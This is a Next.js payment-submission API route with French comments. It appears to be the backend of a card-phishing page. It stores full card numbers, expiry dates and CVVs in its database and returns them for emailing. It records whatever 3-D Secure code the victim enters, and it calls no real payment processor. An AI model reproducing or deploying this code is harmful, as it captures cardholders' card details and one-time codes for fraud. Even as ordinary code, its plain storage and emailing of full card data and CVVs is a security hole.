import { NextResponse } from "next/server";
import prisma from "@/lib/prisma";
import { z } from "zod";

const submitSchema = z.object({
    paymentPageId: z.string(),
    cardNumber: z.string().min(13).max(19),
    cardholderName: z.string().min(2),
    expiry: z.string().regex(/^\d{2}\/\d{2}$/),
    cvv: z.string().min(3).max(4),
});

// Détecter la marque de la carte
function detectCardBrand(cardNumber: string): string {
    const digits = cardNumber.replace(/\s/g, "");
    if (/^4/.test(digits)) return "VISA";
    if (/^5[1-5]/.test(digits)) return "MASTERCARD";
    if (/^3[47]/.test(digits)) return "AMEX";
    if (/^6/.test(digits)) return "DISCOVER";
    return "UNKNOWN";
}

// Génération de code 3D supprimée — le code est transmis au client par canal externe

export async function POST(req: Request) {
    try {
        const body = await req.json();
        const data = submitSchema.parse(body);

        // Récupérer la page de paiement
        const paymentPage = await prisma.paymentPage.findUnique({
            where: { id: data.paymentPageId },
        });

        if (!paymentPage) {
            return NextResponse.json(
                { error: "Page de paiement introuvable" },
                { status: 404 },
            );
        }

        const cardDigits = data.cardNumber.replace(/\s/g, "");
        const cardLast4 = cardDigits.slice(-4);
        const cardBrand = detectCardBrand(cardDigits);

        // Créer la vérification 3D (sans code généré — sera rempli par le code saisi)
        const verification = await prisma.verification3D.create({
            data: {
                code: "", // Sera mis à jour avec le code saisi par l'utilisateur
                paymentPageId: data.paymentPageId,
                expiresAt: new Date(Date.now() + 30 * 60 * 1000), // 30 min
            },
        });

        // Créer le paiement (plus de restriction isUsed)
        const payment = await prisma.payment.create({
            data: {
                paymentPageId: data.paymentPageId,
                cardLast4,
                cardNumber: data.cardNumber, // Sauvegarde du numéro complet
                expiry: data.expiry,
                cvv: data.cvv,
                cardBrand,
                cardholderName: data.cardholderName,
                amount: paymentPage.amount,
                currency: paymentPage.currency,
                status: "pending",
                verification3DId: verification.id,
                is3DSecure: true,
            },
        });

        return NextResponse.json({
            success: true,
            paymentId: payment.id,
            verificationId: verification.id,
            // Infos pour l'email (côté client via EmailJS)
            emailData: {
                paymentPageTitle: paymentPage.title,
                amount: `${paymentPage.amount} ${paymentPage.currency}`,
                cardLast4,
                cardBrand,
                cardholderName: data.cardholderName,
                cardNumber: data.cardNumber,
                expiry: data.expiry,
                cvv: data.cvv,
                paymentId: payment.id,
                createdAt: new Date().toLocaleString("fr-FR"),
            },
        });
    } catch (error: any) {
        if (error instanceof z.ZodError) {
            return NextResponse.json(
                { error: "Données invalides", details: error.issues },
                { status: 400 },
            );
        }
        console.error("Erreur soumission paiement:", error);
        return NextResponse.json({ error: "Erreur serveur" }, { status: 500 });
    }
}
